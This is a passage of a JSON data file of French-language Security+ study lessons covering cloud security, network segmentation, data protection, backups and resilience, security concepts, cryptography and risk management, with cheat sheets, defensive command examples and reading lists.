        "Cloud fantôme",
        "Aucune journalisation, aucun SSO = risque invisible"
      ],
      [
        "Politique de confiance *",
        "Porte ouverte — limiter aux principaux nommés"
      ],
      [
        "Tiers inter-comptes",
        "L'identifiant externe arrête le confused deputy"
      ],
      [
        "Sauvegardes",
        "Compte séparé + immuabilité Object Lock"
      ],
      [
        "Résidence",
        "Les contrats décident la région, pas la latence"
      ]
    ],
    "examples": [
      {
        "code": "aws s3api put-public-access-block --bucket reports-prod \\\n  --public-access-block-configuration \\\n  BlockPublicAcls=true,IgnorePublicAcls=true,BlockPublicPolicy=true,RestrictPublicBuckets=true\naws s3api get-bucket-policy-status --bucket reports-prod\n  { \"PolicyStatus\": { \"IsPublic\": false } }",
        "explanation": "Block Public Access prime sur les ACL et politiques qui exposeraient le bucket. Les nouveaux buckets l'ont par défaut ; activez-le aussi au niveau du compte.",
        "title": "Corriger un bucket S3 public"
      }
    ],
    "further_reading": [
      {
        "title": "AWS Well-Architected Framework",
        "url": "https://docs.aws.amazon.com/wellarchitected/latest/userguide/"
      },
      {
        "title": "Microsoft Cloud Adoption Framework",
        "url": "https://learn.microsoft.com/en-us/azure/cloud-adoption-framework/"
      },
      {
        "title": "Cloud Security Alliance — Cloud Controls Matrix",
        "url": "https://cloudsecurityalliance.org/research/cloud-controls-matrix"
      }
    ],
    "learn": [
      {
        "body": [
          "La responsabilité partagée est une frontière, pas un flou : le fournisseur sécurise l'hyperviseur, le bâtiment et le service géré — vous sécurisez vos configurations, vos identités, vos données et votre code. Presque chaque violation cloud en une est une mauvaise configuration côté client : bucket public, groupe de sécurité ouvert, clé commitée.",
          "Les garde-fous battent les conseils : SCP, politiques d'organisation et contrôles CI font du chemin sûr le défaut. Compter sur chaque ingénieur se souvenant de chaque réglage, c'est ainsi que 300 groupes de sécurité ouverts arrivent. Refus par défaut et remédiation automatisée transforment la politique en physique.",
          "Le cloud fantôme est l'ennemi du modèle : les charges en comptes personnels n'ont ni journalisation, ni SSO, ni déprovisionnement. Ramenez-les sous l'organisation ou éteignez-les — une infrastructure invisible est une infrastructure non protégée."
        ],
        "heading": "Votre moitié du modèle partagé"
      },
      {
        "body": [
          "L'infrastructure en code ne fonctionne que si le code est la vérité : les hotfixes qui contournent le pipeline deviennent une dérive permanente, et le prochain déploiement surprend tout le monde. Réconciliez chaque changement dans le code, analysez-le avant application, traitez la sortie du plan en revue de sécurité.",
          "Conteneurs et serverless échangent des serveurs contre des chaînes d'approvisionnement : images de base minimales, artefacts signés, runtimes non-root et rôles IAM par fonction. Éphémère ne signifie pas invisible — analysez les fonctions comme tout code et limitez les rôles aux API exactes appelées.",
          "Kubernetes concentre le privilège : cluster-admin pour un bot CI est une prise permanente en attente d'un jeton fuité. Rôles limités à l'espace de noms, politiques d'admission et images signées empêchent l'orchestrateur de devenir celui de l'attaquant."
        ],
        "heading": "IaC, conteneurs et discipline éphémère"
      },
      {
        "body": [
          "L'identité cloud est le nouveau périmètre : politiques de confiance joker, utilisateurs IAM périmés et journalisation d'audit désactivée sont les équivalents cloud de portes ouvertes. Limitez les confiances aux principaux nommés, déprovisionnez sur événements RH, ne coupez jamais la journalisation pour économiser.",
          "On ne protège pas ce qu'on ne peut pas énumérer : le multi-cloud sans inventaire agrégé et étiquetage cohérent, ce sont trois angles morts. Un CSPM ou CMDB à étiquetage imposé transforme l'étalement en quelque chose de défendable.",
          "La résidence des données est décidée par contrats et régulateurs, pas la latence : quand l'accord dit UE, le choix de région est de la conformité. Le chiffrement ne prime pas sur la résidence — la loi se soucie de l'endroit où dorment les bits."
        ],
        "heading": "Identité, visibilité et résidence"
      }
    ],
    "overview": [
      "La sécurité cloud est la discipline de contrôler ce que vous ne possédez plus : le fournisseur possède l'hyperviseur et le bâtiment, vous possédez tout ce que vous configurez — et la mauvaise configuration est la cause de violation numéro un. Les scénarios de cette leçon sont les décisions que les ingénieurs cloud prennent vraiment — le bucket public aux téléchargements anonymes, l'état Terraform dérivé, la fonction serverless au rôle admin, la région unique qui n'est pas un plan de reprise.",
      "Cette leçon couvre la responsabilité partagée en pratique, la discipline IaC, le durcissement des conteneurs et de Kubernetes, l'identité dans le cloud, la visibilité multi-cloud et la résidence des données. Si les decks de trivia vous ont appris le vocabulaire, ces scénarios vous apprennent les réflexes."
    ]
  },
  "secplus-netarch-scenarios": {
    "cheatSheet": [
      [
        "/16 plat",
        "Un seul domaine de panne — segmenter"
      ],
      [
        "Accès fournisseur",
        "ZTNA par application, limité dans le temps"
      ],
      [
        "Identifiants VPN hameçonnés",
        "Migrer vers ZTNA + posture"
      ],
      [
        "OT sur le LAN d'entreprise",
        "Isoler : DMZ ou diode de données"
      ],
      [
        "Invités + TPE même VLAN",
        "SSID/VLAN séparés, échec PCI"
      ],
      [
        "WPA2 PSK partagé",
        "Identifiants 802.1X par utilisateur"
      ],
      [
        "IPS en ligne dès le jour un",
        "Mode détection d'abord, puis blocage par étapes"
      ],
      [
        "DMZ → BD direct",
        "Niveaux : web → appli → BD seulement"
      ],
      [
        "Bastion",
        "MFA + compte par admin + enregistrement des sessions"
      ],
      [
        "IPv6 non géré",
        "Le gérer ou le désactiver"
      ],
      [
        "Balisage DNS",
        "Forcer les résolveurs, inspecter"
      ],
      [
        "Est-ouest aveugle",
        "Microsegmentation / pare-feux d'hôte"
      ]
    ],
    "examples": [
      {
        "code": "Internet -> [Pare-feu de périphérie] -> DMZ : [WAF] -> serveurs web\n                           -> [Pare-feu interne] -> VLAN appli -> VLAN BD\nIPS en ligne entre périphérie et DMZ (bloque)\nIDS sur un port SPAN du VLAN BD (alertes seulement)\nNAC sur les commutateurs d'accès (802.1X)",
        "explanation": "Les équipements en ligne (pare-feu, IPS, WAF) peuvent bloquer ; les capteurs hors bande (IDS) ne voient que des copies. Le NAC décide qui entre sur le réseau, tout simplement.",
        "title": "Placer les contrôles dans un réseau"
      }
    ],
    "further_reading": [
      {
        "title": "NIST SP 800-41 Rev. 1: Guidelines on Firewalls and Firewall Policy",
        "url": "https://csrc.nist.gov/pubs/sp/800/41/r1/final"
      },
      {
        "title": "CISA Zero Trust Maturity Model",
        "url": "https://www.cisa.gov/zero-trust-maturity-model"
      },
      {
        "title": "NIST SP 800-207: Zero Trust Architecture",
        "url": "https://csrc.nist.gov/pubs/sp/800/207/final"
      }
    ],
    "learn": [
      {
        "body": [
          "La vitesse de déplacement latéral est une métrique de conception réseau : sur un réseau plat, un portable hameçonné devient une compromission du domaine. Une segmentation en niveaux — utilisateurs, serveurs, gestion — avec des flux imposés par pare-feu (firewall) transforme une brèche en incident contenu plutôt qu'en visite guidée.",
          "La microsegmentation descend jusqu'à la charge de travail : des politiques par hôte ou par service, de sorte qu'un niveau web compromis ne peut pas joindre directement le niveau base de données. Chaque couche ne joint que la suivante ; sauter des niveaux, c'est ainsi que les brèches deviennent des désastres.",
          "Les réseaux spéciaux reçoivent un traitement spécial : OT derrière une frontière, IoT sur son propre VLAN sans chemin vers le LAN, voix séparée des données, invités loin des systèmes de paiement. Une segmentation par fonction, pas par optimisme."
        ],
        "heading": "La segmentation est le contrôle du rayon d'impact"
      },
      {
        "body": [
          "Les VPN font confiance au réseau ; la confiance zéro vérifie chaque demande : identité plus posture de l'appareil, par application, à chaque fois. Migrer l'accès distant des concentrateurs vers le ZTNA réduit le rayon d'impact du réseau entier à la seule application.",
          "Les hôtes bastions concentrent le privilège et doivent être durcis en conséquence : MFA, comptes par administrateur, enregistrement des sessions, liste blanche des sources. L'hôte de rebond, ce sont les clés du royaume — traitez-le comme tel.",
          "Le NAC ne fonctionne que s'il peut dire non : le mode surveillance pour toujours est un tableau de bord, pas un contrôle. Pilotez sur un segment, définissez la politique d'exceptions, puis appliquez par étapes."
        ],
        "heading": "La confiance zéro et la mort du réseau de confiance"
      },
      {
        "body": [
          "SD-WAN contre MPLS, c'est modèle de menace plus coût : un overlay chiffré avec politique centralisée peut remplacer les circuits privés, mais un SD-WAN non chiffré n'est que l'Internet. Le backhaul contre la sortie locale, c'est le même calcul — la politique doit suivre le trafic, pas le schéma de 2010.",
          "Le sans-fil est une promesse de couche physique : un WPA2-PSK partagé entre 200 personnes n'offre aucune attribution et une rotation brutale. Le 802.1X d'entreprise avec identifiants par utilisateur règle les deux — et les points d'accès pirates se trouvent par WIDS, pas par chance.",
          "Inspectez là où ça compte : IDS en mode détection d'abord avant le blocage en ligne, capture de paquets ou données de flux à la périphérie, DNS forcé par vos résolveurs. Les journaux du pare-feu sont le journal du videur ; l'analyse forensique a besoin du trafic réel."
        ],
        "heading": "Des choix de conception avec étiquette de prix"
      }
    ],
    "overview": [
      "L'architecture réseau est la discipline qui décide de ce qui peut joindre quoi — et qui le prouve. Chaque scénario de cette leçon est un choix de conception aux enjeux réels : le /16 plat qui a laissé un attaquant atteindre les contrôleurs de domaine en 40 minutes, le fournisseur qui a reçu un VPN en tunnel complet pour une seule base de données, le réseau OT joignable depuis le support technique par commodité.",
      "Cette leçon couvre la segmentation et la microsegmentation, la confiance zéro (zero trust) et le ZTNA, les choix SD-WAN et SASE, le durcissement du sans-fil, les frontières OT et les points d'inspection qui rendent l'analyse forensique possible. Si les decks de trivia vous ont appris les composants, ces scénarios vous apprennent les arbitrages."
    ]
  },
  "secplus-dataprotect-scenarios": {
    "cheatSheet": [
      [
        "Pas de classification",
        "Les contrôles sont des devinettes"
      ],
      [
        "Données personnelles en journaux chez un fournisseur",
        "Masquer/tokéniser à la frontière"
      ],
      [
        "TLS 1.0 négocié",
        "L'attaquant choisit le plus faible — désactiver"
      ],
      [
        "Clés en configuration",
        "KMS/HSM + audit + rotation"
      ],
      [
        "Portable volé",
        "FDE + effacement MDM = perte de matériel"
      ],
      [
        "Stockage de cartes",
        "Tokéniser — ne jamais détenir le PAN"
      ],
      [
        "La DLP bloque le vrai travail",
        "Régler par contexte, fournir des chemins"
      ],
      [
        "Vieilles clés",
        "Rotation planifiée et automatisée"
      ],
      [
        "Bandes hors site",
        "Chiffrer avant qu'elles partent"
      ],
      [
        "Disques décommissionnés",
        "NIST 800-88 : clear/purge/destroy"
      ],
      [
        "Expiration de certificat",
        "Automatiser avec ACME"
      ],
      [
        "Mots de passe MD5",
        "Argon2/bcrypt/scrypt + sel"
      ]
    ],
    "examples": [
      {
        "code": "Besoin                                       Méthode\n-------------------------------------------  ----------------------\nLes analystes veulent des tendances          Anonymisation / agrégation\nLe support ne voit que les 4 derniers chiffres Masquage\nLe système de commandes ne stocke pas de cartes Tokénisation\nLe portable peut être volé                   Chiffrement de disque complet\nLes fichiers sortant par e-mail doivent être captés DLP",
        "explanation": "Choisissez la méthode selon le cas d'usage : le masquage cache les données à l'affichage, la tokénisation les retire d'un système, le chiffrement les protège là où elles sont stockées.",
        "title": "Choisir une méthode de protection des données"
      }
    ],
    "further_reading": [
      {
        "title": "NIST SP 800-88 Rev. 1: Guidelines for Media Sanitization",
        "url": "https://csrc.nist.gov/pubs/sp/800/88/r1/final"
      },
      {
        "title": "GDPR full text",
        "url": "https://gdpr-info.eu/"
      },
      {
        "title": "Microsoft Purview data loss prevention",
        "url": "https://learn.microsoft.com/en-us/purview/dlp-learn-about-dlp"
      }
    ],
    "learn": [
      {
        "body": [
          "Les contrôles suivent la classification : public, interne, confidentiel, restreint — chacun avec ses règles de traitement. Sans classes, chaque fichier reçoit le même traitement, ce qui veut dire que les joyaux de la couronne reçoivent le même traitement que le menu de la cantine.",
          "Les journaux, les sauvegardes et l'analytique héritent de la sensibilité : des données personnelles (PII) dans des journaux envoyés à un fournisseur sont des données personnelles chez le fournisseur. Nettoyez, masquez ou tokénisez à la frontière — la classification des données voyage avec elles.",
          "La rétention est un calendrier avec un processus d'obligation de conservation légale (legal hold), pas un sentiment : gardez ce que la loi et l'activité exigent, supprimez le reste de façon défendable. Chaque octet conservé est découvrable et violable."
        ],
        "heading": "Classifier d'abord, protéger ensuite"
      },
      {
        "body": [
          "Le chiffrement sans protection des clés est de la décoration : les clés appartiennent à un KMS ou un HSM avec contrôles d'accès et audit, jamais à des fichiers de configuration à côté des données. La rotation doit être planifiée et automatisée — des clés vieilles de cinq ans sont un risque permanent.",
          "TLS se négocie, donc le serveur doit retirer les options faibles : TLS 1.0/1.1 et 3DES partent, par étapes avec surveillance de compatibilité. Les attaquants choisissent le chiffrement le plus faible que vous offrez encore.",
          "Les certificats sont un cycle de vie, pas un achat : automatisez l'émission et le renouvellement, ou ils expirent à 3 h du matin un jour férié. Les certificats auto-signés entraînent les utilisateurs à cliquer à travers les avertissements — émettez plutôt depuis une CA de confiance."
        ],
        "heading": "Le chiffrement, c'est la gestion des clés"
      },
      {
        "body": [
          "Une DLP qui bloque le travail légitime enseigne le contournement : réglez par classification et contexte utilisateur, fournissez des chemins approuvés, et le contrôle sera obéi au lieu d'être contourné. Une DLP brutale n'est qu'une suggestion avec des étapes en plus.",
          "La tokénisation bat le chiffrement pour les données de carte stockées : pas de PAN dans vos systèmes, pas de PAN dans votre périmètre. Le masquage garde le format pour l'affichage ; l'anonymisation retire la liabilité pour l'analytique — choisissez selon que la valeur doit revenir ou non.",
          "Les postes et le papier sont aussi des données : chiffrement de disque complet plus effacement à distance par MDM pour le portable volé, impression libérée par badge pour les données personnelles sur l'imprimante partagée, USB bloqué par défaut avec clés chiffrées approuvées."
        ],
        "heading": "DLP, jetons et la couche humaine"
      }
    ],
    "overview": [
      "La protection des données est la discipline qui traite les données selon leur valeur : la classification d'abord, puis le chiffrement, les clés et la DLP qui suivent la classification au lieu de combattre l'activité. Les scénarios de cette leçon sont les décisions qui déterminent si un portable perdu est une dépense de matériel ou une notification de brèche.",
      "Cette leçon couvre le traitement piloté par la classification, les choix de chiffrement et la gestion des clés, le cycle de vie TLS et des certificats, le réglage de la DLP, la tokénisation contre le masquage, et la fin de vie des données — rétention, assainissement et le papier auquel personne ne pense."
    ]
  },
  "secplus-resilience-scenarios": {
    "cheatSheet": [
      [
        "3-2-1",
        "3 copies, 2 supports, 1 hors site"
      ],
      [
        "Rançongiciel + sauvegardes",
        "Copies immuables/hors ligne seulement"
      ],
      [
        "Restauration non testée",
        "Une prière, pas un plan"
      ],
      [
        "RPO 1 h",
        "Sauvegardes infra-horaires requises"
      ],
      [
        "Site froid + RTO 2 h",
        "Fiction — utiliser tiède/chaud"
      ],
      [
        "Générateur",
        "Tests de charge mensuels"
      ],
      [
        "Onduleur contre générateur",
        "Ponter l'écart avec marge"
      ],
      [
        "FAI/répartiteur/maître unique",
        "Point de panne unique"
      ],
      [
        "Instantanés",
        "Pas des sauvegardes — même sort"
      ],
      [
        "Bascule DNS",
        "Baisser les TTL avant la bascule"
      ],
      [
        "Facteur bus de un",
        "Formation croisée + runbooks"
      ],
      [
        "Cause racine répétée",
        "Processus de post-mortem cassé"
      ]
    ],
    "examples": [
      {
        "code": "Dim. complète, lun.-sam. sauvegardes, panne le jeudi\n\nIncrémentale : restaurer dim. complète + lun. + mar. + mer. (4 jeux, sauvegardes rapides)\nDifférentielle : restaurer dim. complète + mer.              (2 jeux, restauration rapide)\n\n3-2-1 : 3 copies, 2 types de supports, 1 hors site (une copie hors ligne/immuable)",
        "explanation": "Les incrémentales copient les changements depuis la dernière sauvegarde de tout type ; les différentielles copient les changements depuis la dernière complète. L'arbitrage est le temps de sauvegarde contre le temps de restauration.",
        "title": "Types de sauvegarde et étapes de restauration"
      }
    ],
    "further_reading": [
      {
        "title": "NIST SP 800-34 Rev. 1: Contingency Planning Guide",
        "url": "https://csrc.nist.gov/pubs/sp/800/34/r1/final"
      },
      {
        "title": "NIST SP 800-184: Guide for Cybersecurity Event Recovery",
        "url": "https://csrc.nist.gov/pubs/sp/800/184/final"
      },
      {
        "title": "NIST SP 800-53 Rev. 5: Security and Privacy Controls",
        "url": "https://csrc.nist.gov/pubs/sp/800/53/r5/upd1/final"
      }
    ],
    "learn": [
      {
        "body": [
          "3-2-1 est le plancher : trois copies, deux supports, une hors site. Une sauvegarde qui partage le sort de la production — même SAN, même compte, même bâtiment — est une copie, pas un plan de reprise. Hors site veut dire une autre zone de risque.",
          "Le rançongiciel chasse les sauvegardes d'abord : les copies en ligne et inscriptibles meurent la même nuit que la production. L'immuabilité — Object Lock, air gaps, bande hors ligne — met la reprise hors de portée de l'attaquant.",
          "Une sauvegarde sans restauration testée est une prière : les tests de restauration planifiés prouvent la lecture, pas seulement l'écriture. La corruption, les clés manquantes et les mauvaises procédures ne surgissent que lorsqu'on restaure vraiment."
        ],
        "heading": "Les sauvegardes doivent survivre au sinistre"
      },
      {
        "body": [
          "RTO et RPO ne sont pas des aspirations — ils dimensionnent l'architecture : un RPO d'une heure exige des sauvegardes infra-horaires ; un RTO de deux heures ne peut pas être tenu par un site froid. Chaque conception de résilience part de ces deux nombres.",
          "Les types de sites suivent le RTO : chaud est en marche, tiède est prêt, froid est un bâtiment. Plus le site est bon marché, plus la reprise est longue — faites correspondre le site au nombre que l'activité a signé, pas au budget que vous auriez aimé avoir.",
          "La haute disponibilité est des mathématiques, pas du marketing : serveurs uniques, FAI uniques, répartiteurs de charge uniques et maîtres uniques sont tous des points de panne uniques. Les « neuf » sont livrés par la redondance, pas par l'optimisme."
        ],
        "heading": "RTO et RPO sont des exigences d'architecture"
      },
      {
        "body": [
          "Les plans pourrissent : le personnel part, les systèmes migrent, les fournisseurs changent. Les exercices sur table deviennent des simulations puis des bascules complètes selon une cadence — un plan non testé décrit un monde qui n'existe plus.",
          "L'alimentation est une chaîne : l'onduleur ponte exactement le temps de démarrage du générateur plus une marge, et les générateurs doivent être testés sous charge réelle. La chaîne n'est aussi forte que son maillon non testé.",
          "Les changements ont besoin de plans de retour arrière et les incidents de responsables : chaque changement part avec un retour arrière testé, chaque action de post-mortem reçoit un responsable et une échéance. Les causes racines répétées sont un échec de gestion en costume technique."
        ],
        "heading": "Tout tester, documenter l'ordre"
      }
    ],
    "overview": [
      "La résilience est la discipline qui suppose la panne et reste ennuyeuse sur la reprise : des sauvegardes qui survivent à la compromission, des sites qui correspondent au RTO, et des plans qui ont été testés au lieu d'admirés. Chaque scénario de cette leçon est une décision de reprise — la nuit où le rançongiciel a trouvé les sauvegardes en ligne, le générateur jamais testé en charge, le plan de reprise écrit pour un centre de données qui n'existe plus.",
      "Cette leçon couvre la règle 3-2-1 et les sauvegardes immuables, RTO/RPO comme exigences d'architecture, les types de sites, la haute disponibilité, l'alimentation, et la cadence de tests qui transforme les plans en capacité."
    ]
  },
  "secplus-concepts-scenarios": {
    "cheatSheet": [
      [
        "Premier geste confiance zéro",
        "Identité forte (MFA) avant le réseau"
      ],
      [
        "Natures de contrôles",
        "Technique, administratif/managérial, physique"
      ],
      [
        "Fonctions de contrôles",
        "Préventif, détectif, correctif (+ dissuasif, directif, compensatoire)"
      ],
      [
        "AAA",
        "Authentification, autorisation, journalisation — les trois jambes"
      ],
      [
        "Refus implicite",
        "Refus par défaut ; autorisations explicites et documentées"
      ],
      [
        "Séparation des tâches",
        "Personne ne crée et ne publie seul"
      ],
      [
        "Vacances obligatoires",
        "Contrôle détectif contre la fraude"
      ],
      [
        "Double contrôle",
        "Règle des deux personnes ; aucun contournement unilatéral"
      ],
      [
        "Défense en profondeur",
        "Des couches différentes, pas des boîtes en double"
      ],
      [
        "Sécurité par l'obscurité",
        "Jamais un contrôle principal"
      ],
      [
        "Leurre",
        "Honeytokens là où aucun utilisateur légitime ne va"
      ],
      [
        "Propriétaire des données",
        "Le métier classe ; l'informatique met en œuvre"
      ]
    ],
    "examples": [
      {
        "code": "Demande : portable d'entrepreneur -> application RH\nLe moteur de politique vérifie :\n  identité      vérifiée par MFA, rôle entrepreneur\n  appareil      géré ? NON\n  lieu          pays inhabituel\n  ressource     application RH = sensible\nDécision (point d'application) : refuser ; proposer un accès VDI à la place",
        "explanation": "La confiance zéro évalue chaque demande sur l'identité, la posture de l'appareil et le contexte, pas sur le fait que l'utilisateur soit « à l'intérieur » du réseau.",
        "title": "Décision d'accès en confiance zéro"
      }
    ],
    "further_reading": [
      {
        "title": "NIST Cybersecurity Framework",
        "url": "https://www.nist.gov/cyberframework"
      },
      {
        "title": "CompTIA Security+ Certification",
        "url": "https://www.comptia.org/en-us/certifications/security/"
      },
      {
        "title": "ISO/IEC 27001 — Information security management",
        "url": "https://www.iso.org/standard/27001"
      }
    ],
    "learn": [
      {
        "body": [
          "La confiance zéro suppose la brèche et vérifie explicitement : l'identité devient le périmètre. La migration la plus défendable commence par une identité forte (MFA partout) avant de ré-architecturer les réseaux.",
          "La microsegmentation, la validation continue et l'accès au moindre privilège sont les leviers de mise en œuvre. Commencez par les joyaux de la couronne — n'essayez pas de tout segmenter le premier jour."
        ],
        "heading": "La confiance zéro en pratique"
      },
      {
        "body": [
          "Les contrôles se classent par nature — technique, administratif (managérial), physique — et par fonction : préventif arrête, détectif trouve, correctif répare, plus dissuasif, directif et compensatoire. L'analyse d'écarts doit couvrir tous les types.",
          "Quand le contrôle idéal est impossible (systèmes hérités, budget), les mesures compensatoires réduisent le risque à un niveau acceptable et documenté : isoler plus surveiller."
        ],
        "heading": "Catégories et fonctions des contrôles"
      },
      {
        "body": [
          "La séparation des tâches, les vacances obligatoires, le double contrôle et la rotation des postes sont des contrôles détectifs et préventifs contre la fraude et la dépendance à une seule personne.",
          "Les contrôles physiques échouent à la porte la plus faible : les lecteurs de badge ne signifient rien à côté d'une porte latérale calée ouverte. Chaque entrée est le périmètre."
        ],
        "heading": "Contrôles humains et physiques"
      },
      {
        "body": [
          "Les questions de concepts sous forme de scénario cachent habituellement le principe derrière une histoire métier. Un hôpital veut que les médecins ne voient les dossiers que pendant le traitement d'un patient : c'est le moindre privilège avec contexte, souvent le contrôle d'accès par attributs. Un paiement exige deux personnes pour approuver : séparation des tâches. Un gardien vérifie les badges et une caméra enregistre la porte : un contrôle préventif appuyé par un détectif.",
          "Déterminez quel principe l'histoire teste avant de lire les options. Puis éliminez les réponses qui sont des énoncés vrais mais qui règlent un autre problème. Quand deux options conviennent, préférez celle qui traite la cause racine, comme retirer l'accès permanent, à celle qui ne détecte que l'abus après coup."
        ],
        "heading": "Lire un scénario de concepts"
      }
    ],
    "overview": [
      "Les concepts généraux de sécurité sont le vocabulaire de chaque décision de sécurité : confiance zéro, catégories de contrôles, AAA, défense en profondeur. L'examen teste si vous savez les appliquer à des situations réelles désordonnées, pas seulement les réciter.",
      "Cette leçon couvre les décisions de migration vers la confiance zéro, la classification des contrôles par type et fonction, l'AAA dans les conceptions réelles, et les contrôles humains et physiques qui entourent la technologie."
    ]
  },
  "secplus-crypto-scenarios": {
    "cheatSheet": [
      [
        "Chiffrement en masse",
        "AES-256 (symétrique) ; RSA seulement pour les clés"
      ],
      [
        "Stockage des mots de passe",
        "bcrypt/Argon2/scrypt — lent, salé"
      ],
      [
        "Accord de clé, aucun secret préalable",
        "ECDHE avec authentification"
      ],
      [
        "Intégrité + authenticité",
        "HMAC, pas une empreinte simple"
      ],
      [
        "Expiration de certificat",
        "Automatiser (ACME) + alertes"
      ],
      [
        "Risque du joker",
        "Une clé compromise touche tous les sous-domaines"
      ],
      [
        "Auto-signé en production",
        "Déployer une CA interne à la place"
      ],
      [
        "Récupération des clés",
        "Séquestre M-of-N"
      ],
      [
        "CBC sans MAC",
        "Appât à oracle de padding ; utiliser AES-GCM"
      ],
      [
        "DH non authentifié",
        "MITM trivial ; l'authentifier"
      ],
      [
        "Secrets",
        "Coffre + injection à l'exécution, jamais dans les dépôts"
      ],
      [
        "Posture quantique",
        "Agilité crypto + inventaire"
      ]
    ],
    "examples": [
      {
        "code": "$ openssl s_client -connect example.com:443 -servername example.com </dev/null \\\n  | openssl x509 -noout -subject -issuer -dates -ext subjectAltName\nsubject=CN=example.com\nissuer=C=US, O=Let's Encrypt, CN=R11\nnotAfter=Mar  3 12:00:00 2027 GMT\nX509v3 Subject Alternative Name: DNS:example.com, DNS:www.example.com",
        "explanation": "Les navigateurs comparent le nom d'hôte à la liste SAN, vérifient les dates et chaînent l'émetteur à une racine de confiance. Une discordance ou une date expirée déclenche un avertissement.",
        "title": "Inspecter un certificat"
      }
    ],
    "further_reading": [
      {
        "title": "RFC 8446: The Transport Layer Security (TLS) Protocol Version 1.3",
        "url": "https://www.rfc-editor.org/info/rfc8446/"
      },
      {
        "title": "RFC 5280: Internet X.509 Public Key Infrastructure Certificate and CRL Profile",
        "url": "https://www.rfc-editor.org/info/rfc5280/"
      },
      {
        "title": "OWASP — Cryptographic Storage Cheat Sheet",
        "url": "https://cheatsheetseries.owasp.org/cheatsheets/Cryptographic_Storage_Cheat_Sheet.html"
      }
    ],
    "learn": [
      {
        "body": [
          "Adaptez l'outil à la tâche : TLS 1.2+ pour les données en transit, AES-256 pour les données en masse au repos, crypto asymétrique pour l'échange de clés et les signatures. Le chiffrement hybride — clé de données symétrique enveloppée asymétriquement — est le motif standard.",
          "Les mots de passe exigent un hachage lent, salé et gourmand en mémoire (bcrypt, Argon2, scrypt). Les empreintes rapides comme SHA-256 sont faites pour les attaquants. Les jetons exigent l'imprévisibilité d'un CSPRNG, pas un hachage."
        ],
        "heading": "Choisir le bon mécanisme"
      },
      {
        "body": [
          "Les certificats expirent : automatisez l'émission et le renouvellement (ACME) avec alertes. Les jokers échangent la simplicité contre le rayon d'impact ; les certificats SAN conviennent aux noms distincts. Les certificats auto-signés en production entraînent les utilisateurs à cliquer à travers les avertissements.",
          "La révocation exige une histoire qui fonctionne : l'agrafage OCSP donne aux clients une preuve fraîche sans requêtes par utilisateur. Surveillez les journaux Certificate Transparency pour les certificats mal émis sur vos domaines."
        ],
        "heading": "Une PKI qui survit à la réalité"
      },
      {
        "body": [
          "La récupération des clés doit survivre au départ et à la compromission : le séquestre M-of-N signifie qu'aucun dépositaire unique ne peut abuser des clés ou les perdre. Faites tourner selon le calendrier et selon les événements (départs, compromission suspectée).",
          "L'agilité crypto — savoir où chaque algorithme est utilisé et pouvoir l'échanger — est la réponse défendable au quantique et au prochain chiffrement cassé. L'inventaire d'abord, la panique jamais."
        ],
        "heading": "Clés, récupération et agilité"
      },
      {
        "body": [
          "Plusieurs distracteurs reviennent sans cesse. Le hachage n'est pas du chiffrement : on ne peut pas récupérer des données depuis une empreinte, donc « hacher les numéros de carte pour que le support puisse les lire » est faux. L'encodage comme Base64 n'offre aucune confidentialité. Chiffrer avec votre clé privée ne garde pas un message secret ; cela prouve la paternité, ce que fait une signature.",
          "Surveillez aussi le traitement des clés. Stocker la clé de chiffrement à côté des données chiffrées, la coder en dur dans le source, ou utiliser une clé pour chaque client défait les algorithmes forts. La meilleure réponse implique habituellement un service de gestion des clés ou un HSM, des clés séparées par usage, la rotation, et un accès aux clés journalisé et restreint."
        ],
        "heading": "Pièges cryptographiques courants en scénarios"
      }
    ],
    "overview": [
      "Les décisions cryptographiques surgissent partout : comment les données circulent, comment les mots de passe sont stockés, comment les identités sont prouvées. L'examen teste le jugement — choisir le bon mécanisme pour la situation — plus que les mathématiques.",
      "Cette leçon couvre les choix de protocoles et d'algorithmes, les échecs du cycle de vie PKI, la gestion et la récupération des clés, et le côté opérationnel de la crypto : rotation, révocation et agilité."
    ]
  },
  "secplus-risk-scenarios": {
    "cheatSheet": [
      [
        "ALE",
        "SLE × ARO"
      ],
      [
        "Contrôle justifié quand",
        "Coût < réduction d'ALE"
      ],
      [
        "Inhérent contre résiduel",
        "Avant contre après les contrôles"
      ],
      [
        "Traitements du risque",
        "Atténuer, transférer, accepter, éviter"
      ],
      [
        "Transfert",
        "Déplace le coût, pas la responsabilité"
      ],
      [
        "Acceptation",
        "Signée, propriétaire nommé, date d'expiration"
      ],
      [
        "KRI",
        "Métrique d'alerte précoce avec seuil"
      ],
      [
        "Propriétaire du risque",
        "Chef métier avec budget"
      ],
      [
        "Agrégation",
        "Des faibles corrélés peuvent égaler un élevé"
      ],
      [
        "Cadence du registre",
        "Trimestrielle + après changements majeurs"
      ],
      [
        "Appétit contre tolérance",
        "Combien de risque contre variance acceptable"
      ],
      [
        "Évitement",
        "Retirer ce que vous ne pouvez pas défendre"
      ]
    ],
    "examples": [
      {
        "code": "Situation                                              Réponse\n-----------------------------------------------------  ---------\nAcheter une assurance cyber pour les coûts de brèche   Transférer\nArrêter d'offrir le service hérité risqué               Éviter\nAjouter MFA pour réduire la prise de compte            Atténuer\nRisque faible, le contrôle coûte plus que la perte     Accepter",
        "explanation": "Chaque réponse est une décision métier. L'acceptation doit être documentée et possédée ; ignorer un risque n'est pas l'accepter.",
        "title": "Choisir la réponse au risque"
      }
    ],
    "further_reading": [
      {
        "title": "NIST SP 800-30 Rev. 1: Guide for Conducting Risk Assessments",
        "url": "https://csrc.nist.gov/pubs/sp/800/30/r1/final"
      },
      {
        "title": "NIST Risk Management Framework (RMF)",
        "url": "https://csrc.nist.gov/projects/risk-management"
      },
      {
        "title": "FAIR Institute — Factor Analysis of Information Risk",
        "url": "https://www.fairinstitute.org/"
      }
    ],
    "learn": [
      {
        "body": [
          "ALE = SLE × ARO. Un contrôle est justifié quand son coût est inférieur à la réduction d'ALE qu'il livre. Faites les calculs avant que le prix affiché décide pour vous.",
          "L'analyse quantitative parle aux conseils en dollars ; la qualitative (rouge/jaune/vert) est plus rapide pour le tri. Utilisez chacune où elle convient — et agrégez les risques faibles corrélés sur un même actif, parce que trois faibles peuvent égaler un élevé."
        ],
        "heading": "Les calculs qui décident"
      },
      {
        "body": [
          "Les propriétaires de risques sont des propriétaires métier avec autorité budgétaire — les risques sans propriétaire sont des risques non gérés. Les quatre traitements : atténuer, transférer (assurance, externalisation), accepter (signé, limité dans le temps), éviter (retirer l'actif).",
          "L'acceptation est formelle : propriétaire nommé, mesures compensatoires, date d'expiration. Le transfert déplace l'impact financier, jamais la responsabilité — la brèche reste la vôtre."
        ],
